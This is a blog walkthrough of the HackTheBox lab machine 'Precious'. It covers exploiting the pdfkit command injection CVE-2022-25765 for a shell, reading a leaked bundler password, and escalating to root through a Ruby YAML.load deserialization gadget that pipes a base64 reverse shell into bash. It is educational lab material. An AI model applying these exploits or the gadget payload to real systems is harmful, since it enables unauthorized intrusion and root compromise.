---
title: "Hackthebox Precious Walkthrough"
description: "Hackthebox Precious Walkthrough"
date: 2026-12-10 22:41:57 +0530
categories: [Walkthrough]
tags: [hackthebox,Precious,Walkthrough,Linux]
image :
    path : /assets/img/precious/banner.png
---

- Precious is a Linux Easy Level Machine . a PDF-generation site uses a vulnerable pdfkit for command injection , a leftover bundler config leaks a user's password , and a root-run Ruby script with `YAML.load` is a textbook insecure deserialization for root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.228.98 --min-rate=5000 -oN precious.nmap

22/tcp open  ssh     OpenSSH 8.4p1 Debian
80/tcp open  http    nginx 1.18.0
|_http-title: Did not follow redirect to http://precious.htb/
```

- i add `precious.htb` and find a small app that takes a URL and renders that page to a PDF . the generated PDF metadata shows it was made with `pdfkit` .

![](/assets/img/precious/20260107091457.png)
![](/assets/img/precious/20260107091711.png)
![](/assets/img/precious/20260107091737.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- pdfkit before 0.8.6 is vulnerable to `CVE-2022-25765` , a command injection through the URL parameter , because it shells out to wkhtmltopdf without sanitising the input . there's a ready exploit for it .

![](/assets/img/precious/20260107100813.png)
![](/assets/img/precious/20260107095708.png)
![](/assets/img/precious/20260107100456.png)

```
$ python3 exploit-CVE-2022-25765.py -s 10.10.14.61 8888 -w http://precious.htb/ -p url
EXPLOIT: Payload sent to website!
```

- that gives me a shell as `ruby` .

```
ruby@precious:/var/www/pdfapp$ whoami
ruby
```

- in ruby's home , `.bundle/config` holds hardcoded credentials used to pull gems .

```
ruby@precious:~/.bundle$ cat config
BUNDLE_HTTPS://RUBYGEMS__ORG/: "henry:Q3c1AqGHtoI0aXAYFH"
```

- those log me in over SSH as henry , who owns the user flag .

```
$ ssh henry@10.129.228.98   # Q3c1AqGHtoI0aXAYFH
henry@precious:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `sudo -l` lets henry run a Ruby script as root .

```
henry@precious:~$ sudo -l
    (root) NOPASSWD: /usr/bin/ruby /opt/update_dependencies.rb
```

- the script does `YAML.load(File.read("dependencies.yml"))` using a relative path , and `YAML.load` in this Ruby version happily instantiates arbitrary objects . that's insecure deserialization . i drop a crafted `dependencies.yml` in my working directory that abuses the Gem gadget chain to run a command .

```
--- !ruby/object:Gem::Installer ... method_id: :system
    git_set: echo <base64 reverse shell> | base64 -d | bash
```

- running the sudo script from that directory executes my payload as root .

```
henry@precious:/tmp$ sudo /usr/bin/ruby /opt/update_dependencies.rb
root@precious:/tmp# cat /root/root.txt
```

- Precious done . a pdfkit command injection for the foothold , leaked bundler creds for the user , and a Ruby `YAML.load` deserialization gadget for root . a great little intro to Ruby object-injection .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
